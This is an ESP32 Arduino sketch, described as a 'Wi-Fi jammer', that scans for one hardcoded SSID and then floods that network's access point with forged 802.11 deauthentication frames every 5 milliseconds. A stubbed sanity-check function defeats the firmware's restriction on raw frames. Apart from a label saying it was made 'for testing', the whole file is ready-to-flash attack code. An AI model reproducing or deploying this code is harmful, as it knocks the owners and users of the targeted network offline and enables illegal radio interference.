/*
================================================================================
ESP32 Wi-Fi Jammer
Targets a specific SSID and disrupts its connection.
Created by Jules for testing purposes.
================================================================================
*/

#include "WiFi.h"
#include "esp_wifi.h"
#include "esp_log.h"
#include "esp_err.h"
#include "string.h"

// ================================================================================
// CONFIGURAZIONE WIFI JAMMER
// ================================================================================
const char* WIFI_SSID = "SKYWIFI_JXEFE";

// ================================================================================
// WSL BYPASSER IMPLEMENTATION
// (from https://github.com/risinek/esp32-wifi-penetration-tool)
// ================================================================================

// Deauthentication frame template
static const uint8_t deauth_frame_default[] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xf0, 0xff, 0x02, 0x00
};

// This function is the key to bypassing the Wi-Fi stack's restrictions.
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3){
    return 0;
}

void wsl_bypasser_send_raw_frame(const uint8_t *frame_buffer, int size){
    esp_wifi_80211_tx(WIFI_IF_STA, frame_buffer, size, false);
}

void wsl_bypasser_send_deauth_frame(const wifi_ap_record_t *ap_record){
    uint8_t deauth_frame[sizeof(deauth_frame_default)];
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap_record->bssid, 6);
    memcpy(&deauth_frame[16], ap_record->bssid, 6);

    wsl_bypasser_send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
}

// ================================================================================
// VARIABILI GLOBALI
// ================================================================================
wifi_ap_record_t target_ap;
bool target_locked = false;

// ================================================================================
// FUNZIONI PRINCIPALI
// ================================================================================
void scanAndFindTarget() {
  Serial.println("Scanning for Wi-Fi networks...");
  int n = WiFi.scanNetworks();
  Serial.println("Scan complete.");

  if (n == 0) {
    Serial.println("No networks found.");
  } else {
    Serial.print(n);
    Serial.println(" networks found.");
    for (int i = 0; i < n; ++i) {
      if (strcmp(WIFI_SSID, WiFi.SSID(i).c_str()) == 0) {
        Serial.print("Target network found: ");
        Serial.println(WiFi.SSID(i));
        Serial.print("BSSID: ");
        Serial.println(WiFi.BSSIDstr(i));
        Serial.print("Channel: ");
        Serial.println(WiFi.channel(i));

        target_ap.rssi = WiFi.RSSI(i);
        target_ap.authmode = WiFi.encryptionType(i);
        target_ap.primary = WiFi.channel(i);
        memcpy(target_ap.bssid, WiFi.BSSID(i), 6);

        target_locked = true;
        return;
      }
    }
  }
  Serial.println("Target network not found.");
}

void setup() {
  Serial.begin(115200);

  // Imposta l'ESP32 in modalità station
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  // Initialize WiFi
  wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
  esp_wifi_init(&cfg);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();

  scanAndFindTarget();

  if (target_locked) {
    // Imposta il canale Wi-Fi
    esp_wifi_set_channel(target_ap.primary, WIFI_SECOND_CHAN_NONE);
    Serial.println("Wi-Fi channel set.");
  }
}

void loop() {
  if (target_locked) {
    Serial.println("Sending deauthentication frame...");
    wsl_bypasser_send_deauth_frame(&target_ap);
    delay(5); // Invia pacchetti a intervalli regolari
  } else {
    Serial.println("No target. Rescanning...");
    scanAndFindTarget();
    delay(5000);
  }
}
